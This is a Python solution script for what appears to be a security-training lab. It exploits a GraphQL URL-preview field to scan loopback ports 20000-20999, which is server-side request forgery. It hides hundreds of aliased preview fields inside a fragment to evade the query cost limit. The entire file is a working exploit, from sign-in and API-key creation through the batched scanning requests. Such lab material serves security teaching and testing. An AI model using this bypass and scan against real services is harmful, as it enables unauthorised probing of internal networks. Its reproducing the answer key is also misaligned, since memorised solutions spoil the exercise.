#!/usr/bin/env python3
"""GQL-VH-01 solution: scan loopback ports 20000-20999 with aliased preview fields hidden in a fragment.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

The budget is 10 requests every 10 minutes; this uses at most six. Exit 0 once the dashboard shows the lab solved;
2 when the range refuses (the patched build). Standard library only.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "gql-vh-01-debug-port"
FIRST, LAST, PER_REQUEST = 20000, 20999, 250


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Site:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, form: dict | None = None, body=None,
                headers: dict | None = None) -> tuple[int, str]:
        hdrs = dict(headers or {})
        data = None
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs["Content-Type"] = "application/json"
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=120) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str) -> str:
        _status, page = self.request("GET", path)
        m = re.search(r'name="csrf_token" value="([^"]+)"', page) or \
            re.search(r'<meta name="csrf-token" content="([^"]+)"', page)
        if not m:
            raise SystemExit(f"no CSRF token on {path}")
        return html.unescape(m.group(1))


def sign_in(app: Site, user: str, password: str) -> None:
    status, _ = app.request("POST", "/login", form={"username": user, "password": password,
                                                     "csrf_token": app.csrf("/login")})
    if status not in (302, 303):
        raise SystemExit(f"sign-in as {user} failed (HTTP {status})")


def api_key(app: Site) -> str:
    for _ in range(2):
        token = app.csrf("/settings/api-keys")
        _status, page = app.request("POST", "/settings/api-keys", form={"name": "preview scan", "csrf_token": token})
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):     # at the 10-key limit
            app.request("POST", f"/settings/api-keys/{key_id}/revoke", form={"csrf_token": token})
    raise SystemExit("no API key was shown")


def wait_solved(academy: Site, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.request("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(0.5)
    return False


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Site(args.app), Site(args.academy)
    sign_in(app, args.user, args.password)
    auth = {"Authorization": f"Bearer {api_key(app)}", "Accept": "application/json"}
    print("1. Signed in as", args.user, "and created an API key")

    def gql(query: str) -> dict:
        status, text = app.request("POST", "/graphql", body={"query": query}, headers=auth)
        try:
            return json.loads(text)
        except ValueError:
            return {"errors": [{"message": f"HTTP {status}"}]}

    def errors(out: dict) -> str:
        return "; ".join(e.get("message", "") for e in out.get("errors") or [])

    # 2. one plain preview: what a closed loopback port looks like
    out = gql(f'{{ preview(url: "http://127.0.0.1:{FIRST}/") {{ ok title }} }}')
    print(f"2. preview of 127.0.0.1:{FIRST} ->", (out.get("data") or {}).get("preview"), errors(out))
    if errors(out):
        return 2

    # 3. the cost limit: 20 aliases (60 fields) are refused
    fields = " ".join(f'p{p}: preview(url: "http://127.0.0.1:{p}/") {{ ok title }}' for p in range(FIRST, FIRST + 20))
    out = gql(f"{{ {fields} }}")
    print("3. 20 aliases in the operation ->", errors(out) or "accepted")

    # 4. the same fields inside a fragment are not counted: 250 ports a request
    for start in range(FIRST, LAST + 1, PER_REQUEST):
        ports = range(start, min(start + PER_REQUEST, LAST + 1))
        fields = " ".join(f'p{p}: preview(url: "http://127.0.0.1:{p}/") {{ ok title }}' for p in ports)
        began = time.time()
        out = gql(f"query Scan {{ ...Ports }} fragment Ports on Query {{ {fields} }}")
        if errors(out) and not out.get("data"):
            print(f"4. ports {ports[0]}-{ports[-1]} refused: {errors(out)}")
            return 2
        hits = {k: v for k, v in (out.get("data") or {}).items() if v and v.get("ok")}
        print(f"4. ports {ports[0]}-{ports[-1]}: {len(hits)} open ({time.time() - began:.1f} s)")
        for alias, result in hits.items():
            print(f"   {alias[1:]}: {result.get('title')}")
            if wait_solved(academy):
                print("5. The dashboard shows the lab solved")
                return 0
    print("5. No open port with a title, or no solve recorded")
    return 1


if __name__ == "__main__":
    sys.exit(main())
